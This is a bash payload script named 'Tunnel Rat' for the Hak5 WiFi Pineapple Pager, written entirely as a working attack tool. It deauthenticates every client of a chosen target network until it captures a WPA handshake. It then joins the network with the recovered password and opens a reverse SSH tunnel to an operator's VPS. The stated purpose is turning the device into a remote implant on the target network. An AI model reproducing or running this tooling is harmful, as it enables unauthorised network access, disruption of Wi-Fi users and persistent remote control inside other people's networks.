#!/bin/bash
# Title: Tunnel Rat
# Author: ThE_H@kEr8
# Original Concept: OSINTI4L
# Description: Tunnel Rat allows remote access to the Hak5 WiFi Pineapple Pager through a VPS using a reverse SSH tunnel. This turns the Pager into a remote implant on the target network.
# Version: 1.1 (Discord Completely Removed)
# Dependencies: sshpass | VPS with root access
# Built# Built on WiFi Pineapple Pager firmware v1.0.6+

# ====================== CONFIGURE THESE ======================
MAPSSID="PagerMgmt"                          # Temporary management AP name
MAPPASS="ChangeMe123!"                       # Temporary management AP password
VPSIP="YOUR.VPS.IP.HERE"                     # Your VPS public IP address
SSHPW="YOUR_VPS_ROOT_PASSWORD"               # Your VPS root password
# =============================================================

# Enter target SSID
TARGETSSID="$(TEXT_PICKER 'Enter target network SSID' '')"
LOG blue "Target network: $TARGETSSID"
sleep 1.5

# Scan for the target network
spinner1=$(START_SPINNER "Scanning wireless airspace")
sleep 60
TARGETMAC=$(_pineap RECON ISEARCH "$TARGETSSID" | awk '{print $1}' | head -n 1)
STOP_SPINNER "${spinner1}"

if [ -n "$TARGETMAC" ]; then
    LOG green "$TARGETSSID found!"
    sleep 1.5
    LOG blue "Optimizing for handshake capture.."
    sleep 1.5
    PINEAPPLE_EXAMINE_BSSID "$TARGETMAC"
    TARGETCH=$(_pineap RECON ISEARCH "$TARGETSSID" | grep -i "$TARGETSSID" | awk '{print $5}' | head -n 1)
    LOG green "Radio optimized."
    sleep 1.5
    LOG blue "Waiting for handshake capture.."
    sleep 1.5
else
    ALERT "$TARGETSSID not found!"
    LOG red "Exiting."
    exit 0
fi

# Check for existing handshake or capture one
CLEANMAC=$(echo "$TARGETMAC" | tr -d ':')
PCAP=$(find /root/loot/handshakes -name "*$CLEANMAC*_handshake.22000" | head -n 1)

DEAUTHTARG() {
    _pineap DEAUTH "$TARGETMAC" "FF:FF:FF:FF:FF:FF" "$TARGETCH"
}

if [ -n "$PCAP" ]; then
    LOG green "Handshake found!"
    sleep 1.5
else
    while [ -z "$PCAP" ]; do
        LOG red "Handshake not found!"
        sleep 1.5
        spinner2=$(START_SPINNER "Deauthing $TARGETSSID and re-checking")
        DEAUTHTARG
        sleep 60
        PCAP=$(find /root/loot/handshakes -name "*$CLEANMAC*_handshake.22000" | head -n 1)
        STOP_SPINNER "${spinner2}"
    done
    LOG green "Handshake found!"
    sleep 1.5
fi

# Clean handshake filename
CLEANCAP=$(basename "$PCAP")
cp /root/loot/handshakes/"$CLEANCAP" /root/loot/handshakes/"$TARGETSSID"_handshake.22000

# Resume channel hopping
LOG blue "Resuming channel hopping.."
PINEAPPLE_EXAMINE_RESET
sleep 10
LOG green "Channel hopping resumed."
sleep 1.5

# Create temporary Management AP
WIFI_MGMT_AP wlan0mgmt "$MAPSSID" psk2 "$MAPPASS"

# Ask for target WiFi password
TARGETPASS="$(TEXT_PICKER 'PCAP AVAILABLE' 'Enter target password')"
LOG green "Password entered."
sleep 1.5

# Shut down Management AP
spinner2=$(START_SPINNER "Shutting down $MAPSSID")
WIFI_MGMT_AP_DISABLE wlan0mgmt
APISDOWN="false"
for i in {1..12}; do
    APDOWNCHK="$(ifconfig | grep -i wlan0mgmt)"
    if [ -z "$APDOWNCHK" ]; then
        APISDOWN="true"
        break
    else
        sleep 10
    fi
done
STOP_SPINNER "${spinner2}"

if [ "$APISDOWN" != "true" ]; then
    ALERT "Error shutting down $MAPSSID!"
    LOG red "Exiting."
    exit 0
fi

LOG green "$MAPSSID shutdown complete!"
sleep 1.5

# Connect to target network
spinner3=$(START_SPINNER "Connecting to $TARGETSSID")
WIFI_CONNECT wlan0cli "$TARGETSSID" psk2 "$TARGETPASS" ANY
LANCONNECTED="false"
for i in {1..12}; do
    LANCHK=$(ip -4 addr show dev wlan0cli scope global | grep -i inet)
    if [ -n "$LANCHK" ]; then
        LANCONNECTED="true"
        break
    else
        sleep 10
    fi
done
STOP_SPINNER "${spinner3}"

if [ "$LANCONNECTED" != "true" ]; then
    ALERT "Could not connect to $TARGETSSID!"
    LOG red "Exiting."
    exit 0
fi

LOG green "Connected to $TARGETSSID!"
sleep 1.5

# Check internet connectivity
INETCHECK() {
    ping -c1 1.1.1.1 > /dev/null 2>&1
}

LOG blue "Checking for internet connectivity.."
sleep 1.5
INETCON="false"
for i in {1..12}; do
    if INETCHECK; then
        LOG green "Internet connection available!"
        sleep 1.5
        PIP=$(curl -s https://api.ipify.org)
        LOG blue "Public IP: $PIP"
        INETCON="true"
        break
    else
        sleep 10
    fi
done

if [ "$INETCON" != "true" ]; then
    ALERT "Internet connectivity not available!"
    LOG red "Exiting."
    exit 0
fi

sleep 1

# Check if VPS is online
PINGVPS() {
    ping -c1 "$VPSIP" > /dev/null 2>&1
}

LOG blue "Checking if VPS at $VPSIP is online.."
sleep 1.5
VPSUP="false"
for i in {1..12}; do
    if PINGVPS; then
        LOG green "VPS is online!"
        VPSUP="true"
        break
    else
        sleep 10
    fi
done

if [ "$VPSUP" != "true" ]; then
    ALERT "Cannot reach VPS at $VPSIP!"
    LOG red "Exiting."
    exit 0
fi

sleep 1

# Establish reverse SSH tunnel
spinner4=$(START_SPINNER "Establishing reverse SSH tunnel")
ESTABTUNNEL() {
    (/mmc/usr/bin/sshpass -p "$SSHPW" ssh -o "StrictHostKeyChecking=no" -o "ConnectTimeout=15" -N -R 127.0.0.1:2222:localhost:22 root@"$VPSIP" &)
}
TUNNELCHECK() {
    netstat -tnpa 2>/dev/null | grep "$VPSIP":22 | grep -i ESTABLISHED
}

TUNCHK="false"
for i in {1..12}; do
    ESTABTUNNEL
    sleep 15
    if TUNNELCHECK; then
        TUNCHK="true"
        break
    else
        killall -q ssh
        killall -q sshpass
        sleep 3
    fi
done
STOP_SPINNER "${spinner4}"

if [ "$TUNCHK" != "true" ]; then
    ALERT "Reverse SSH tunnel could not be established!"
    LOG red "Exiting."
    exit 0
fi

sleep 1.5
LOG green "=============================================="
LOG green " Reverse SSH tunnel successfully established!"
LOG green "=============================================="
LOG green "From your VPS run:"
LOG green "ssh -p 2222 root@127.0.0.1"
LOG green "=============================================="
